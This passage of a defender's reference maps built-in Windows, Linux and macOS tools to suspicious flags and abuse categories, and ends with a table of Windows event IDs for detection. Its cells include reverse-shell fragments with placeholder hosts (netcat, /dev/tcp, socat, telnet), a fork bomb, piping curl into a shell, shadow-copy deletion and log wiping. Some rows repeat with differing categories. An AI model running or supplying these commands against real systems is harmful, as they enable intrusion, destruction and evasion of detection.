| reg | `add`<br>`save`<br>`export` | Persistence |
| regasm | `<dll>`<br>`/U <dll>` | Execution |
| regedit | `/s`<br>`/e` | Persistence |
| regini | `<script.ini>`<br>`-m \\host` | Persistence |
| regsvcs | `<dll>` | Execution |
| regsvr32 | `/s /n /u /i:<url>.sct scrobj.dll` | Execution |
| replace | `/a`<br>`/r`<br>`/w` | Evasion |
| robocopy | `/E /MIR /COPYALL /R:0 /W:0` | Collection |
| route | `print`<br>`add <dest> mask <mask> <gw>` | Tunneling |
| rpcping | `/s <host>`<br>`/u /p` | Recon |
| runas | `/user:`<br>`/netonly`<br>`/savecred` | Credential |
| rundll32 | `javascript:"\..\mshtml,RunHTMLApplication "`<br>`<dll>,<entry>` | Execution |
| sc | `create`<br>`config`<br>`start`<br>`\\host start` | Persistence |
| schtasks | `/create /tn /tr /sc onlogon /ru SYSTEM /rl highest /f` | Persistence |
| secedit | `/export /cfg` | Recon |
| sort | `< file`<br>`/o`<br>`/unique` | Collection |
| subst | `<X:> <dir>`<br>`/d` | Evasion |
| syncappvpublishingserver | `"n;<ps1> \| IEX"` | Execution |
| systeminfo | `/s /u /p` | Recon |
| takeown | `/f /a /r /d y` | Evasion |
| taskkill | `/f /im`<br>`/pid`<br>`/t` | Evasion |
| tasklist | `/v /svc`<br>`/s /u /p` | Recon |
| tftp | `-i <host> GET/PUT` | Transfer |
| tracert | `-d` | Recon |
| type | `<file>` | Collection |
| vssadmin | `delete shadows /all /quiet` | AntiForensics |
| wbadmin | `delete backup -keepVersions:0` | AntiForensics |
| wevtutil | `cl`<br>`clear-log`<br>`epl` | AntiForensics |
| where | `/r <dir> <pattern>` | Recon |
| whoami | `/all`<br>`/priv`<br>`/groups` | Recon |
| winrm | `invoke Create wmicimv2/Win32_Process` | Lateral |
| wmic | `process call create`<br>`/node:`<br>`/user: /password:` | Execution |
| wscript | `<script.vbs>`<br>`//e:vbscript` | Execution |
| wsreset | `HKCU\Software\Classes\AppX<Place Holder>\Shell\open\command` | Evasion |
| wuauclt | `/UpdateDeploymentProvider <dll> /RunHandlerComServer` | Execution |
| xcopy | `/E /H /I /Y /Q` | Collection |

## Linux A-Z

| Tool | Suspicious flags/parameters | One-word abuse category |
|---|---|---|
| : (null) | `:(){ :\|:& };:` | DoS |
| alias | `alias ls='<Place Holder>'`<br>`alias sudo='<Place Holder>'` | Persistence |
| anacron | `/etc/anacrontab` | Persistence |
| apt | `install -y`<br>`download`<br>`source` | Install |
| apt-cache | `search`<br>`show`<br>`policy` | Recon |
| apt-get | `install -y`<br>`--force-yes`<br>`source` | Install |
| arp | `-s -d -i` | ARPMITM |
| at | `now +1min -f`<br>`-q`<br>`-t` | Execution |
| atq | `-q` | Recon |
| atrm | `<jobid>` | AntiForensics |
| auditctl | `-e 0`<br>`-D`<br>`-a never,exit -S all`<br>`-R` | DisableAudit |
| aureport | `-au`<br>`-l`<br>`-x`<br>`-u` | Recon |
| ausearch | `-i -m USER_LOGIN`<br>`-ua`<br>`-x`<br>`-k`<br>`-ts/-te` | Recon |
| awk | `/inet/tcp/`<br>`BEGIN{`<br>`system()`<br>`-v` | Execution |
| awk | `-F:`<br>`BEGIN{system()}`<br>`$3==0` | Execute |
| awk | `system()`<br>`/bin/sh` | CodeExec |
| base32 | `-d`<br>`-w 0` | Obfuscation |
| base64 | `-d`<br>`-w 0`<br>`-i` | Obfuscation |
| basenc | `--base58btc`<br>`--z85`<br>`--base64url`<br>`--base2lsbf`<br>`-d` | Obfuscation |
| bash (invocation) | `-c`<br>`-i`<br>`--rcfile`<br>`--noprofile --norc`<br>`-s` | Execution |
| batch | `-f payload` | Execution |
| blkid | `-p`<br>`-o value`<br>`-s` | Recon |
| busctl | `call`<br>`list`<br>`introspect`<br>`monitor` | MethodInvoke |
| busybox | `nc H P -e /bin/sh` | Execution |
| bzip2 | `-c`<br>`-d`<br>`-9` | Compression |
| bzip2 | `-9`<br>`-k` | Staging |
| cat | `/etc/shadow`<br>`/proc/kcore`<br>`>` | Credentials |
| chage | `-M -1`<br>`-E -1`<br>`-d 0`<br>`-l` | Persistence |
| chattr | `+i`<br>`+a`<br>`-i`<br>`-a`<br>`-R` | Persistence |
| chattr | `+i`<br>`+a`<br>`+A` | Persistence |
| chcon | `-t bin_t`<br>`-t httpd_sys_script_t`<br>`-R` | Evasion |
| chgrp | `-R`<br>`root`<br>`www-data` | Masquerading |
| chkconfig | `--add`<br>`--level N on`<br>`--list` | Persistence |
| chmod | `4755`<br>`u+s`<br>`777`<br>`+x` | Escalation |
| chown | `-R`<br>`root:root`<br>`www-data` | Masquerading |
| chpasswd | `-e`<br>`-c SHA512`<br>`user:pass` | Credential |
| chroot | `DIR cmd`<br>`.` | Escape |
| chsh | `-s <arbitrary binary>` | Persistence |
| cp | `-p`<br>`-a`<br>`--preserve=timestamps` | Masquerading |
| cpio | `-o`<br>`-i`<br>`-d`<br>`--no-absolute-filenames` | Staging |
| cron | `/etc/cron.d/`<br>`@reboot` | Persistence |
| crontab | `-e`<br>`-u -e`<br>`-r`<br>`@reboot` | Persistence |
| curl | `-o -O -k -s -S -e -A --proxy -x -d -F -T -C -K -w` | Staging |
| cut | `-d: -f1 /etc/passwd`<br>`-c` | Extraction |
| dbus-send | `--system`<br>`--dest=`<br>`--print-reply` | MethodInvoke |
| dd | `if=/dev/sd*`<br>`of=/dev/sd*`<br>`of=/var/log/*`<br>`conv=noerror,sync` | Destruction |
| dd | `of=/dev/sdX`<br>`if=<img>`<br>`bs=512 count=1` | DataDestruction |
| debugfs | `-w`<br>`-R "lsdel"`<br>`logdump` | Recovery |
| depmod | `-b <dir>`<br>`-C <cfg>`<br>`-F <map>` | ModuleLoad |
| /dev/tcp | `>& /dev/tcp/H/P 0>&1`<br>`<>`<br>`> /dev/tcp/H/P` | Network |
| /dev/udp | `<>/dev/udp/H/P`<br>`>& /dev/udp/H/P` | Network |
| df | `-T`<br>`-h` | Recon |
| dig | `@server -p -t TXT -t ANY -x +short -q` | DNSTunnel |
| dmesg | `-c`<br>`-C` | AntiForensics |
| dmesg | `-c` | AntiForensics |
| dmidecode | `-d <memfile>`<br>`-t`<br>`-s` | Recon |
| dnf | `install ./pkg.rpm`<br>`--nogpgcheck`<br>`config-manager --add-repo` | MaliciousInstall |
| dpkg | `-i`<br>`--unpack --force-all`<br>`--root` | RootInstall |
| dumpe2fs | `-h`<br>`-i` | Recon |
| e2fsck | `-y`<br>`-n`<br>`-b` | Recovery |
| ebtables | `-A -F -j DROP` | Evasion |
| egrep | `-r -i -l` | CredHunt |
| env | `-i`<br>`LD_PRELOAD=`<br>`LD_LIBRARY_PATH=` | Hijacking |
| env | `-i`<br>`-S`<br>`LD_PRELOAD=` | Execution |
| eval | `"$(curl <Place Holder>)"`<br>`$(base64 -d <<< <Place Holder>)` | Execution |
| exec | `-i`<br>`-a name`<br>`-c`<br>`N<>/dev/tcp/H/P` | Execution |
| expect | `-c`<br>`spawn`<br>`expect` | Automation |
| export | `PATH=/tmp:$PATH`<br>`LD_PRELOAD=`<br>`PS1='$(<Place Holder>)`<br>`PROMPT_COMMAND=`<br>`HISTFILE=/dev/null` | Hijacking |
| faillock | `--user <u> --reset`<br>`--dir` | Evasion |
| fdisk | `-l` | Recon |
| fgrep | `-r -F -l` | CredHunt |
| find | `-perm -4000`<br>`-exec`<br>`-newermt`<br>`*shadow*` | Discovery |
| find | `-exec -execdir -delete -perm -4000` | Execute |
| findmnt | `-o`<br>`-R`<br>`-S <src>` | Recon |
| firewall-cmd | `--add-rich-rule --add-port --panic-on --runtime-to-permanent` | Evasion |
| flatpak | `install --from`<br>`override --filesystem` | SandboxOverride |
| flock | `-n`<br>`-w`<br>`-c` | Lock |
| ftp | `-i -n -v -s` | Exfil |
| fuser | `-k -v -u -n` | Disruption |
| gawk | `/inet/tcp/0/H/P` | Execution |
| gcc | `-o`<br>`-z execstack`<br>`-static`<br>`-s` | OnHostCompile |
| gdbus | `call`<br>`introspect` | MethodInvoke |
| gem | `install`<br>`--user-install`<br>`sources --add` | SupplyChain |
| getent | `passwd <name>`<br>`shadow <name>`<br>`group` | Recon |
| git | `-c core.sshCommand`<br>`-c core.hooksPath`<br>`--recurse-submodules`<br>`credential.helper store` | ExecOverride |
| gpasswd | `-a`<br>`-A`<br>`-M`<br>`-R`<br>`-d` | Escalation |
| gpg / gpg2 | `-c --symmetric -e -r -a --batch --passphrase-file --pinentry-mode loopback` | Ransomware |
| grep | `-r -R -i -E -l -o -P` | CredHunt |
| groupadd | `-g 0`<br>`-r` | Escalation |
| groupmod | `-o -g 0`<br>`-n` | Escalation |
| groups | `groups <user>` | Recon |
| gunzip | `-c` | Decode |
| gzip | `-c`<br>`-d`<br>`-9` | Compression |
| gzip | `-9`<br>`-c`<br>`-k` | Staging |
| head | `-n`<br>`-c` | Extraction |
| hexdump | `-C`<br>`-v` | Extraction |
| history | `-c`<br>`-d N`<br>`-w`<br>`-r` | Evasion |
| host | `-T -p -t TXT -a -v` | DNSTunnel |
| hostname | `hostname <new>`<br>`-F <file>`<br>`-I` | Evasion |
| hostnamectl | `set-hostname`<br>`set-chassis`<br>`set-deployment` | Evasion |
| id | `id`<br>`id <user>` | Recon |
| ifconfig | `hw ether up/down inet add` | MACSpoof |
| insmod | `-f` | ModuleLoad |
| install | `-m 4755`<br>`-D`<br>`-o`<br>`-g` | Persistence |
| ip | `link set down addr add/del route add/del neigh` | NetConfig |
| iptables | `-A -I -D -F -X -Z -P -L -j DROP/ACCEPT -s -d` | Evasion |
| iptables-restore | `< /tmp/.rules` | Evasion |
| iptables-save | `> /tmp/.rules` | Recon |
| journalctl | `--rotate`<br>`--vacuum-time`<br>`--vacuum-size` | AntiForensics |
| kexec | `-l`<br>`-e`<br>`--initrd=` | Persistence |
| kill | `-9 PID`<br>`-9 -1`<br>`-STOP PID` | ProcessStop |
| last | `-f <file>`<br>`-i`<br>`-x` | Recon |
| lastb | `-f <file>`<br>`-i` | Recon |
| lastcomm | `<user>`<br>`-f <file>` | Recon |
| lastlog | `-u`<br>`-t` | Recon |
| ld | `-o`<br>`-T`<br>`-shared` | Linking |
| ln | `-s`<br>`-sf` | Symlink |
| localectl | `set-locale`<br>`set-keymap` | Evasion |
| logger | `-t`<br>`-p`<br>`-n -P 514 -d` | Injection |
| loginctl | `enable-linger`<br>`terminate-session` | Persistence |
| loginctl | `list-sessions`<br>`session-status`<br>`terminate-session`<br>`unlock-sessions` | Recon |
| logrotate | `postrotate`<br>`create 0666` | Execution |
| losetup | `-f`<br>`-o <offset>`<br>`-r` | DataHiding |
| ls | `-la`<br>`-R`<br>`-a`<br>`/root`<br>`/etc` | Recon |
| ls | `-a -la -R -i` | Enumerate |
| lsattr | `-a`<br>`-R`<br>`-d` | Evasion |
| lsattr | `-R`<br>`-a` | Recon |
| lsblk | `-f`<br>`-o`<br>`-S` | Recon |
| lscpu | `-e`<br>`-p`<br>`-J` | Recon |
| lsmod | None | Recon |
| lsof | `-i -p -u -n -P -iTCP -iUDP` | Recon |
| lspci | `-nn`<br>`-k` | Recon |
| lsusb | `-v`<br>`-d <vid:pid>` | Recon |
| make | `-f`<br>`-C`<br>`-s` | RecipeExec |
| md5sum | File hash | Fingerprint |
| md5sum | `-c` | Integrity |
| mkdir | `-p`<br>`/tmp`<br>`/dev/shm` | Staging |
| mkdir | `-p`<br>`/dev/shm` | Staging |
| mkfifo | `-m 777`<br>`/tmp/.f`<br>`sh -i`<br>`nc` | Shell |
| mkfs.* | `-F`<br>`-f`<br>`-q`<br>`-L`<br>`-U` | DataDestruction |
| mknod | `p`<br>`b 8 0`<br>`c 1 3` | RawDisk |
| mkswap | `-f`<br>`-L`<br>`-U` | DataHiding |
| mktemp | `-d`<br>`-p` | Staging |
| modinfo | `-F <field>`<br>`-n` | Recon |
| modprobe | `-f`<br>`-d <dir>`<br>`-C <cfg>`<br>`-n` | ModuleLoad |
| mount | `-o loop,bind,remount,exec`<br>`--bind` | DataHiding |
| mv | `-f`<br>`/tmp` | AntiForensics |
| mv | `-f`<br>`-T` | Masquerade |
| nc (third-party) | `-e /bin/sh H P` | Network |
| nc / netcat | `-e -l -p -n -z -u -k -c -L` | ReverseShell |
| ncat | `-e --sh-exec -l -p --ssl --proxy --allow --keep-open` | ReverseShell |
| netstat | `-anpt -tulpn -rn -ap` | Recon |
| newusers | `newusers <file>` | Backdoor |
| nft | `add table/chain/rule flush ruleset list ruleset` | Evasion |
| nice | `-n` | Execution |
| nmcli | `wifi connect <Place Holder> password device show ip address add/del connection up` | NetworkRecon |
| node (third-party) | `-e`<br>`-p` | ReverseShell |
| nohup | `>/dev/null 2>&1 &` | Execution |
| nsenter | `-t 1`<br>`-a`<br>`-m -u -i -n -p` | Escape |
| nsenter | `-t <pid>`<br>`-a`<br>`-m -n -p` | ContainerEscape |
| nslookup | `-server= -port= -type=TXT -query=` | DNSTunnel |
| od | `-A`<br>`-t` | Extraction |
| openssl | `s_client -connect -quiet -ign_eof enc -aes-256-cbc -a -pbkdf2 req -x509 -nodes` | C2Channel |
| pam_tally2 | `--user <u> --reset`<br>`-u -r`<br>`-f` | Evasion (legacy) |
| parted | `-s`<br>`-m` | DataDestruction |
| passwd | `-d`<br>`-l`<br>`-u`<br>`-e`<br>`--stdin` | Credential |
| perl | `-e 'Socket<Place Holder>exec("/bin/sh -i")'` | Execution |
| perl | `-e`<br>`-ne`<br>`-pe`<br>`-M`<br>`-i` | ReverseShell |
| php | `-r`<br>`-S`<br>`-d`<br>`-n`<br>`-a` | CodeExec |
| ping | `-p -s -c -i -f -q -W -n` | Discovery |
| pip3 | `--index-url`<br>`--extra-index-url`<br>`--user`<br>`-r` | SupplyChain |
| pkexec | `--user <u>`<br>`PKEXEC_UID=0` | Escalation |
| printf | `'\NNN'`<br>`%b`<br>`\| sh` | Obfuscation |
| python2 (legacy) | `-c` | LegacyExec |
| python3 | `-c 'socket<Place Holder>dup2<Place Holder>/bin/sh'` | Execution |
| python3 | `-c`<br>`-m http.server`<br>`-I`<br>`-B` | ReverseShell |
| read | `-s`<br>`-p`<br>`< /dev/tcp/H/P`<br>`-u N` | Credentials |
| renice | `19 -p`<br>`-n -20` | Evasion |
| resolvectl | `flush-caches dnssec set-dns set-server query` | DNSRedir |
| rm | `-rf`<br>`--no-preserve-root`<br>`-f /var/log/*` | Destruction |
| rm | `-rf`<br>`-f` | Deletion |
| rmmod | `-f`<br>`-w` | DefenseEvasion |
| route | `route add -host/default gw route del` | Pivot |
| rpm | `-Uvh --force --nodeps`<br>`--noscripts` | RootExec |
| rsync | `-e -a -z -q --partial --bwlimit --daemon --config= --delete` | Exfil |
| ruby | `-e`<br>`-r` | ReverseShell |
| scp | `-o StrictHostKeyChecking=no -P -C -q -r -i -F` | Exfil |
| screen | `-dmS`<br>`-x`<br>`-D -R` | PersistShell |
| script | `-q`<br>`-c`<br>`-f`<br>`-a` | Execution |
| sed | `-i`<br>`-i.bak`<br>`-n '1,5p'`<br>`-e` | Tamper |
| sed | `s///e`<br>`-i` | CodeExec |
| service | `<name> start`<br>`--status-all`<br>`<name> stop` | Persistence |
| set | `+o history`<br>`-x`<br>`-e`<br>`-- $INPUT` | Evasion |
| setopt | `HIST_IGNORE_SPACE`<br>`unset HISTFILE` | Evasion |
| setsid | `-f` | Execution |
| sftp | `-o StrictHostKeyChecking=no -P -b -i -C -R` | Exfil |
| sha1sum | `-c` | Integrity |
| sha256sum | File hash | Fingerprint |
| sha256sum | `-c` | Integrity |
| sha512sum | `-c` | Integrity |
| shopt | `-s extglob`<br>`-s expand_aliases` | Destruction |
| shred | `-u`<br>`-z`<br>`-n 5`<br>`30`<br>`/dev/sd*` | AntiForensics |
| shred | `-u -n 7 -z` | Wipe |
| shred | `-u`<br>`-z`<br>`-n` | DataDestruction |
| shuf | `-n`<br>`-e`<br>`-i` | Transform |
| shutdown | `-r now`<br>`-h now` | Disruption |
| sleep | `sleep N` | Evasion |
| sleep | `3600`<br>`infinity` | Evasion |
| snap | `install --dangerous --devmode --classic` | ConfinementBypass |
| socat | `EXEC: SYSTEM: TCP-LISTEN: OPENSSL: -d -d -v` | PivotShell |
| socat (third-party) | `TCP:H:P EXEC:/bin/sh` | Network |
| sort | `-u`<br>`-t: -k3 -n` | Processing |
| sort | `-u`<br>`-t: -k3 -n` | Transform |
| source (.) | `source /tmp/x`<br>`. /dev/tcp/H/P` | Execution |
| split | `-b`<br>`-l`<br>`-d` | Chunking |
| split | `-b`<br>`-l`<br>`-d` | Staging |
| ss | `-tanp -tulpn -anp state established` | Recon |
| ssh | `-N -R -L -D -W -f -o ProxyCommand -o ProxyJump -tt` | Tunneling |
| ssh-add | `-D -d -L -k -t` | KeyTheft |
| ssh-agent | `-k -s -c -t` | KeyTheft |
| ssh-keygen | `-f -y -p -N "" -t -C -R` | KeyBackdoor |
| sshd | `-d -p -o PermitRootLogin=yes -o AuthorizedKeysFile= -f` | Persistence |
| start-stop-daemon | `--start --exec --background --make-pidfile --chuid` | Daemonize |
| stat | `-c '%n %s %Y'`<br>`-f` | Recon |
| stdbuf | `-o0`<br>`-e0`<br>`-i0` | Execution |
| strace | `-p <pid>`<br>`-e trace=read,write`<br>`-s 4096` | Sniffing |
| strings | `-a`<br>`-n`<br>`-e` | Extraction |
| su | `-`<br>`-c '<cmd>'`<br>`-l` | Escalation |
| sudo | `-u <user>`<br>`-u#0`<br>`-i`<br>`-s`<br>`-E`<br>`env LD_PRELOAD`<br>`-l`<br>`bash -c` | Escalation |
| sudoedit | `sudoedit /etc/sudoers`<br>`SUDO_EDITOR=<mal>` | Escalation |
| swapoff | `-a` | AntiForensics |
| swapon | `-a`<br>`-p`<br>`-o` | DataHiding |
| sysctl | `-w kernel.randomize_va_space=0`<br>`-w net.ipv4.ip_forward=1` | Evasion |
| sysctl | `-w`<br>`-p <file>` | DefenseEvasion |
| systemctl | `enable`<br>`link`<br>`edit`<br>`mask`<br>`kill`<br>`set-default`<br>`reboot` | Persistence |
| systemd-ask-password | None | Phishing |
| systemd-escape | `--path`<br>`--unit` | Masquerading |
| systemd-run | `--on-calendar`<br>`--unit`<br>`--scope`<br>`--shell`<br>`--uid` | Persistence |
| systemd-tmpfiles | `/etc/tmpfiles.d/*.conf`<br>`f+`<br>`w` | Persistence |
| tac | `-r` | Extraction |
| tail | `-f`<br>`-n`<br>`-c` | Watch |
| tail | `-f /dev/null`<br>`-n 0 -f` | Extraction |
| tar | `-czhf -`<br>`--checkpoint-action=exec=`<br>`--to-command` | Staging |
| tcpdump | `-i -w -A -X -s 0 -nn -G -z -U` | Sniffing |
| tee | `-a` | Evasion |
| telinit | `1`<br>`3`<br>`6` | Disruption |
| telnet | `telnet H P \| /bin/bash \| telnet H P2` | Network |
| telnet | `-l -e` | CredHarvest |
| tftp | `-c -m binary -i` | Exfil |
| timedatectl | `set-time`<br>`set-ntp false` | Evasion |
| timeout | `-s`<br>`-k` | Execution |
| tmux | `new-session -d`<br>`attach -t`<br>`send-keys` | PersistShell |
| touch | `-a -m -c -d -t -r` | Timestomp |
| touch | `-t`<br>`-r` | Timestomp |
| tr | `-d -s -cd` | Obfuscate |
| tr | `-d`<br>`'A-Za-z' 'N-ZA-M'` | Decode |
| tracepath | `-p -n -m` | Recon |
| traceroute | `-T -U -p -I -n -m -q` | Recon |
| trap | `'cmd' EXIT`<br>`'cmd' 0`<br>`'cmd' HUP/INT/TERM` | Persistence |
| truncate | `-s 0`<br>`-s -1K`<br>`-c` | LogWipe |
| tune2fs | `-U <uuid>`<br>`-O ^has_journal` | AntiForensics |
| ufw | `allow from deny out to reset disable` | Evasion |
| ulimit | `-c 0`<br>`-u unlimited`<br>`-s unlimited` | Evasion |
| umount | `-l`<br>`-f`<br>`-R` | AntiForensics |
| uname | `-a`<br>`-r`<br>`-m` | Recon |
| uniq | `-c -d -u` | Processing |
| uniq | `-c`<br>`-d` | Transform |
| unshare | `-r`<br>`-m`<br>`-p`<br>`-f`<br>`--mount-proc`<br>`-n`<br>`-U` | Escape |
| unshare | `-r`<br>`-m`<br>`-n`<br>`--mount-proc` | ContainerEscape |
| unzip | `-o`<br>`-d`<br>`-p` | Execution |
| update-alternatives | `--set`<br>`--install` | Hijacking |
| update-rc.d | `defaults`<br>`enable`<br>`-f remove` | Persistence |
| useradd | `-o -u 0 -g 0`<br>`-p`<br>`-G sudo`<br>`-r` | Backdoor |
| userdel | `-r`<br>`-f` | Impact |
| usermod | `-aG sudo\|wheel`<br>`-G`<br>`-o -u 0`<br>`-s`<br>`-p`<br>`-L`<br>`-U` | Escalation |
| utmpdump | `< /var/run/utmp` | Evasion |
| visudo | `-f <path>`<br>`-c` | Escalation |
| w | `-f`<br>`-i`<br>`-s` | Recon |
| watch | `-n`<br>`-x`<br>`-t` | Execution |
| wc | `-l -c -w` | Count |
| wc | `-l`<br>`-c` | Transform |
| wget | `-O --no-check-certificate -q -i -e -b` | Staging |
| who | `-a`<br>`-u`<br>`-b` | Recon |
| wipefs | `-a`<br>`-f`<br>`-o <offset>` | AntiForensics |
| xargs | `-0 -n1 -P -I{} -d` | Execute |
| xargs | `sh -c`<br>`-0`<br>`-P` | Execution |
| xargs | `-I{} sh -c`<br>`-n1 sh` | ShellExec |
| xxd | `-r`<br>`-p`<br>`-i` | Decode |
| xz | `-9`<br>`-k`<br>`-T0` | Staging |
| yum | `localinstall`<br>`--nogpgcheck`<br>`--enablerepo` | MaliciousInstall |
| zcat | None | Decode |
| zip | `-r`<br>`-P`<br>`-e` | Staging |
| ztcp | `-l 4444`<br>`ztcp HOST 4444` | Network |

## macOS A-Z

| Tool | Suspicious flags/parameters | One-word abuse category |
|---|---|---|
| arp | `-s <ip> <mac>`<br>`-d <ip>`<br>`-a` | Recon |
| at | `at -f <Place Holder> now`<br>`echo cmd \| at now + N min`<br>`atq` | Persistence |
| automator | `automator -i <workflow>` | Execution |
| chflags | `hidden`<br>`uchg`<br>`schg`<br>`nouchg`<br>`-R` | Hide |
| chmod | `4755`<br>`u+s`<br>`g+s`<br>`777`<br>`-R` | PrivEsc |
| codesign | `-s -`<br>`-f`<br>`--deep`<br>`--timestamp=none`<br>`-i` | Signing |
| cron / crontab | `crontab -`<br>`-u`<br>`-r`<br>`-l` | Persistence |
| csreq | `-r`<br>`-t` | Recon |
| csrutil (cross-ref) | `disable`<br>`enable`<br>`status` | Evasion |
| defaults | `write <plist-path>`<br>`LSQuarantine -bool false` | Evasion |
| dig | `+short`<br>`TXT`<br>`-x` | C2 |
| diskutil | `eraseDisk`<br>`secureErase`<br>`mount`<br>`unmount`<br>`rename` | Destruction |
| ditto | `-c -k`<br>`-x -k`<br>`--keepParent` | Exfil |
| dscacheutil | `-q user`<br>`-q group`<br>`-q host`<br>`-flushcache` | Recon |
| dscl | `-passwd`<br>`-create`<br>`-append GroupMembership` | Accounts |
| dseditgroup | `-o edit -a <Place Holder> admin`<br>`-o create` | Privilege |
| Emond | `/etc/emond.d/rules/*.plist`<br>`actions: run` | Persistence |
| /etc/periodic | `/etc/periodic/{daily,weekly,monthly}` | Persistence |
| fdesetup | `disable`<br>`list`<br>`remove -user`<br>`add -user` | Encryption |
| find | `-name/-iname "*.pem" "*.key"`<br>`-perm -4000`<br>`-exec`<br>`-delete` | CredAccess |
| fs_usage | `-w`<br>`-f network`<br>`-p <pid>` | Recon |
| hdiutil | `attach`<br>`attach -nobrowse`<br>`create -encryption`<br>`convert -format UDZO` | Staging |
| ifconfig | `en0 <ip>`<br>`en0 up/down`<br>`en0 ether <mac>` | Evasion |
| installer | `-pkg`<br>`-target /`<br>`-allowUntrusted`<br>`-verboseR` | Execution |
| ipconfig | `getifaddr`<br>`getpacket`<br>`set <if> DHCP` | Recon |
| kextload | `kextload /path/x.kext` | Kexts |
| kextstat | `-l`<br>`-b`<br>`-k` | Recon |
| kextunload | `-b <id>` | Kexts |
| kextutil | `-l`<br>`-t`<br>`-b`<br>`-n` | Kexts |
| kmutil | `load -p`<br>`kickstart -p`<br>`configure-boot -c` | Kexts |
| launchctl | `bootstrap`<br>`bootout`<br>`load -w`<br>`-F`<br>`unload -w`<br>`kickstart -k`<br>`setenv`<br>`submit` | Persistence |
| launchd plist keys | `RunAtLoad`<br>`KeepAlive`<br>`ProgramArguments`<br>`WatchPaths`<br>`StartInterval`<br>`StartCalendarInterval` | Persistence |
| log | `erase --all`<br>`config --mode off --subsystem` | Logs |
| Login Items (System Events) | `make login item <Place Holder> hidden:true` | Persistence |
| ls | `-laR`<br>`-O`<br>`-@`<br>`-A` | Recon |
| lsof | `-i`<br>`-iTCP -sTCP:ESTABLISHED`<br>`+L1`<br>`-U`<br>`-nP` | C2 |
| mdfind | `-name`<br>`-onlyin`<br>`-attr`<br>`-count`<br>`-live`<br>`kMDItemWhereFroms` | CredAccess |
| mdimport | `-i <path>`<br>`-d <level>`<br>`-A`<br>`-c` | AntiForensics |
| mdls | `-name kMDItemWhereFroms`<br>`-raw` | Recon |
| mdutil | `-i off`<br>`-E`<br>`-a` | Evasion |
| mount | `-t smbfs`<br>`-t webdav`<br>`mount_osxfuse` | Exfil |
| nc | `-l -p`<br>`-l -k`<br>`<ip> <port>`<br>`< payload \| sh`<br>`-e` | C2 |
| netstat | `-an`<br>`-rn`<br>`-p tcp`<br>`-i`<br>`-x` | Recon |
| nettop | `-p <pid>`<br>`-l <sec>`<br>`-J` | Recon |
| networksetup | `-setwebproxy`<br>`-setsecurewebproxy`<br>`-setsocksfirewallproxy`<br>`-setdnsservers`<br>`-setsearchdomains`<br>`-setnetworkserviceenabled off` | Hijack |
| nohup | `nohup bash -c '<Place Holder>' &` | Persistence |
| nvram | `boot-args=`<br>`-d`<br>`-c` | Firmware |
| open | `-f`<br>`-u`<br>`-a`<br>`-n`<br>`-g`<br>`-j`<br>`-W` | Execution |
| opensnoop (legacy) | `-p <pid>`<br>`-n <name>`<br>`-d <path>` | Recon |
| osacompile | `-o`<br>`-e`<br>`-t app`<br>`-x` | Execution |
| osascript | `-e`<br>`-l JavaScript`<br>`do shell script`<br>`$.system`<br>`NSTask` | Execution |
| pfctl | `-d`<br>`-e`<br>`-f <rules>`<br>`-F all`<br>`-sr`<br>`-sn`<br>`-ss` | Evasion |
| ping | `-c`<br>`-s`<br>`-t`<br>`-i` | C2 |
| pkgbuild / productbuild | `pkgbuild --root`<br>`productbuild --package` | Execution |
| pkgutil | `--expand`<br>`--flatten`<br>`--files`<br>`--bom`<br>`--payload-files` | Execution |
| plutil | `-create`<br>`-insert`<br>`-replace`<br>`-convert`<br>`-extract` | Persistence |
| pmset | `-a sleep 0`<br>`disablesleep 1`<br>`schedule wake` | Persistence |
| profiles | `install -path`<br>`remove -identifier`<br>`status/renew -type enrollment` | Persistence |
| route | `add -net`<br>`change default`<br>`delete`<br>`-n get` | Pivot |
| scutil | `--set HostName/LocalHostName/ComputerName`<br>`--dns`<br>`--proxy`<br>`--nc list` | Evasion |
| security | `dump-keychain -d`<br>`unlock-keychain -p`<br>`find-generic-password -w`<br>`set-key-partition-list -S`<br>`add-generic-password -w`<br>`authorizationdb write` | Keychain |
| sh / bash / zsh | `curl <url> \| sh`<br>`bash -i`<br>`sh -c`<br>`zsh -c` | Execution |
| softwareupdate | `-i -a`<br>`--no-scan`<br>`--background`<br>`--fetch-full-installer` | Masquerade |
| spctl (cross-ref) | `--master-disable` | Evasion |
| sqlite3 | `TCC.db`<br>`History.db` | Data |
| stat | `-f "%N %z %m %Sm"`<br>`-l` | Recon |
| sudo | `-S`<br>`-i`<br>`-u`<br>`-s` | Escalation |
| sysadminctl | `-addUser <Place Holder> -admin`<br>`-secureTokenOn`<br>`-resetPasswordFor` | Credentials |
| sysctl | `-a`<br>`-w net.inet.ip.forwarding=1` | Recon |
| system_profiler | `SPHardwareDataType`<br>`SPSoftwareDataType`<br>`SPInstallHistoryDataType`<br>`SPNetworkDataType`<br>`-xml` | Recon |
| systemextensionsctl | `list`<br>`developer on` | Extensions |
| systemsetup | `-setremotelogin on`<br>`-setcomputername`<br>`-setnetworktimeserver`<br>`-setwakeonnetworkaccess on` | Persistence |
| tccutil | `reset <svc>`<br>`reset All <bundle-id>` | TCC |
| tcpdump | `-i any`<br>`-w`<br>`-X`<br>`-A`<br>`-r` | Sniff |
| traceroute | `-n`<br>`-m`<br>`-I`<br>`-p <port>` | Recon |
| xattr | `-d com.apple.quarantine`<br>`-c`<br>`-r`<br>`-w` | Quarantine |

# Appendix C: Key Event IDs & Log Sources Across Platforms

| Platform | Log / source | Event IDs | What it detects |
|---|---|---|---|
| Windows | Security | 4624 | Logon, LogonType 2/3/4/9/10 + source IP |
| Windows | Security | 4625 | Failed logon, spraying/brute force |
| Windows | Security | 4648/4672 | Explicit creds (runas/PSRemoting), special privileges, admin |
| Windows | Security | 4688 | Process creation (cmdline needs GPO) |
| Windows | Security | 4697 | Service installed |
| Windows | Security | 4720/4728/4732 | Account created, group member added |
| Windows | Security | 1102 (also 104/1100) | Audit/log cleared, Log service stopped |
| Windows | System | 7036/7045 | Service state change / new service installed |
| Windows | Windows PowerShell | 400/403/600 | Engine start/stop/provider, always on |
| Windows | PS Operational | 4103/4104/4105/4106 | Module + script block logging (GPO-gated, 4104 primary) |
| Windows | TaskScheduler Op. | 106/129/141/200/201 | Task registered / ran / deleted |
| Windows | WMI-Activity Op. | 5857/5858/5860/5861 | Providers, temp/permanent consumers, 5861 permanent |
| Windows | Sysmon | 1, 3 | Process (full cmdline) / network connection |
| Windows | Sysmon | 6, 7, 8, 11, 13, 22 | Driver, image load, injection, file, registry, DNS |
| Windows | Defender Op. | 1116/1117/1118/1119 | Detected / remediated / remediation failed / critical remediation error |
| Windows | AppLocker | 8002-8007 | EXE/DLL/script/MSI allowed, audited or blocked (covers .ps1) |
